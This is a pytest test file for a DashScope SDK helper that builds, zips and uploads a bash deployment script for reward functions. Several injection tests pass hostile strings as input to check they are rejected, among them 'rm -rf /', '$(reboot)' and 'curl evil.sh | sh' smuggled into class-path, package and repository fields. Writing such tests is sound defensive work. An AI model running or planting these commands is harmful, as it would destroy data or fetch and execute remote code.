# -*- coding: utf-8 -*-
import stat
import subprocess
import sys
import zipfile
from pathlib import Path

import pytest

from dashscope.applications.finetune.reinforcement import (
    FunctionType,
    InputError,
    OSSUploadError,
)
from dashscope.applications.finetune.reinforcement.common.model import (
    FunctionComponentModel,
)
from dashscope.applications.finetune.reinforcement.common.utils import (
    create_deployment_files,
    generate_agentic_script,
    get_filepath_classname,
    zip_dir,
)


def _generate(fc_pypi_lib="dashscope", **overrides):
    kwargs = {
        "fc_pypi_lib": fc_pypi_lib,
        "fc_pypi_repo": "https://pypi.org/simple",
        "requirements_path": "reqs.txt",
        "func_type": "reward",
        "classpath": "module.path.Processor",
    }
    kwargs.update(overrides)
    return generate_agentic_script(**kwargs)


def _package_arguments(script):
    assignment = next(
        line for line in script.splitlines() if line.startswith("SDK_PACKAGE=")
    )
    output = subprocess.check_output(
        [
            "bash",
            "-c",
            f"{assignment}\n"
            'read -r -a local_packages <<< "$SDK_PACKAGE"\n'
            'printf "<%s>\\n" "${local_packages[@]}"',
        ],
        text=True,
    )
    return output.splitlines()


@pytest.mark.parametrize(
    "value",
    [
        'mod.Class"; rm -rf / #',
        "mod.$(whoami)",
        "mod.`id`",
        "mod.Class\necho pwned",
        "mod.Class extra",
    ],
)
def test_classpath_shell_injection_is_rejected(value):
    with pytest.raises(InputError):
        _generate(classpath=value)


def test_pypi_repo_shell_injection_is_rejected():
    with pytest.raises(InputError):
        _generate(
            fc_pypi_repo='https://pypi.org/simple"; curl evil.sh | sh; "',
        )


@pytest.mark.parametrize(
    "value",
    [
        "dashscope$(reboot)",
        "./dashscope-2.0.3-py3-none-any.whl; rm -rf /",
        "./*.whl",
        "./x.whl`id`",
        "| curl evil.sh",
    ],
)
def test_sdk_package_shell_injection_is_rejected(value):
    with pytest.raises(InputError):
        _generate(fc_pypi_lib=value)


@pytest.mark.parametrize(
    ("packages", "expected"),
    [
        (
            "./dashscope-2.0.3-py3-none-any.whl",
            ["./dashscope-2.0.3-py3-none-any.whl"],
        ),
        (
            "/abs/torch-1.0.0+cpu.whl ../dist/dashscope.whl",
            ["/abs/torch-1.0.0+cpu.whl", "../dist/dashscope.whl"],
        ),
        ("dashscope[extra]==1.0", ["dashscope[extra]==1.0"]),
        ("dashscope==1.*", ["dashscope==1.*"]),
        (
            "dashscope[extra]==1.0 dashscope==1.*",
            ["dashscope[extra]==1.0", "dashscope==1.*"],
        ),
    ],
)
@pytest.mark.skipif(
    sys.platform == "win32",
    reason=(
        "the deploy script targets POSIX bash; on Windows runners 'bash'"
        " resolves to the WSL stub, which exits 1 without a distro"
    ),
)
def test_package_tokens_reach_pip_without_quote_or_glob_changes(
    packages,
    expected,
):
    script = _generate(fc_pypi_lib=packages)
    assert _package_arguments(script) == [f"<{value}>" for value in expected]


def test_requirements_path_is_shell_quoted():
    script = _generate(requirements_path="my reqs'file.txt")
    assert "REQUIREMENTS_FILE='my reqs'\"'\"'file.txt'" in script


@pytest.mark.parametrize(
    "classpath",
    [
        "functions.reward.Processor",
        "functions/reward.py:Processor",
        r"functions\reward.py:Processor",
    ],
)
def test_generated_start_script_uses_linux_paths_and_lf(tmp_path, classpath):
    (tmp_path / "functions").mkdir()
    (tmp_path / "functions" / "reward.py").write_bytes(
        b"class Processor: pass\n",
    )
    (tmp_path / "functions" / "requirements.txt").write_bytes(b"")
    filepath, classname = get_filepath_classname(classpath)

    create_deployment_files(
        FunctionType.REWARD,
        str(tmp_path),
        filepath,
        classname,
        requirements_path=r"functions\requirements.txt",
    )

    script = (tmp_path / "start.sh").read_bytes()
    assert script.startswith(b"#!/usr/bin/env bash\n")
    assert b"\r\n" not in script
    assert b"PROCESSOR_CLASS=functions.reward.Processor " in script
    assert b"REQUIREMENTS_FILE=functions/requirements.txt\n" in script


def test_deployment_zip_stores_unix_mode_even_for_nonexecutable_script(
    tmp_path,
):
    source = tmp_path / "source"
    source.mkdir()
    (source / "functions").mkdir()
    (source / "functions" / "reward.py").write_bytes(b"")
    start = source / "start.sh"
    start.write_bytes(b"#!/usr/bin/env bash\n")
    start.chmod(0o644)
    archive = tmp_path / "function.zip"

    zip_dir(str(source), str(archive))

    with zipfile.ZipFile(archive) as artifact:
        assert set(artifact.namelist()) == {"start.sh", "functions/reward.py"}
        script = artifact.getinfo("start.sh")
        assert script.create_system == 3
        assert stat.S_ISREG(script.external_attr >> 16)
        assert stat.S_IMODE(script.external_attr >> 16) == 0o755
        assert artifact.read(script) == start.read_bytes()


@pytest.mark.parametrize("fail_upload", [False, True])
async def test_deployment_upload_cleans_temporary_archive(
    tmp_path,
    monkeypatch,
    fail_upload,
):
    (tmp_path / "reward.py").write_bytes(b"class Processor: pass\n")
    component = FunctionComponentModel(
        zipdir=str(tmp_path),
        filepath="reward.py",
        classname="Processor",
        requirements_path=None,
    )
    uploaded = []
    signed_url = "https://example.test/upload"

    async def upload(url, path):
        assert url == signed_url
        with zipfile.ZipFile(path) as artifact:
            assert b"PROCESSOR_CLASS=reward.Processor " in artifact.read(
                "start.sh",
            )
        uploaded.append(Path(path))
        if fail_upload:
            raise OSError("upload failed")

    monkeypatch.setattr(
        "dashscope.applications.finetune.reinforcement.common.model"
        ".upload_zip_to_oss_and_by_signed_url",
        upload,
    )
    if fail_upload:
        with pytest.raises(OSSUploadError):
            await component.to_oss(FunctionType.REWARD, signed_url=signed_url)
    else:
        await component.to_oss(FunctionType.REWARD, signed_url=signed_url)
    assert len(uploaded) == 1
    assert not uploaded[0].exists()
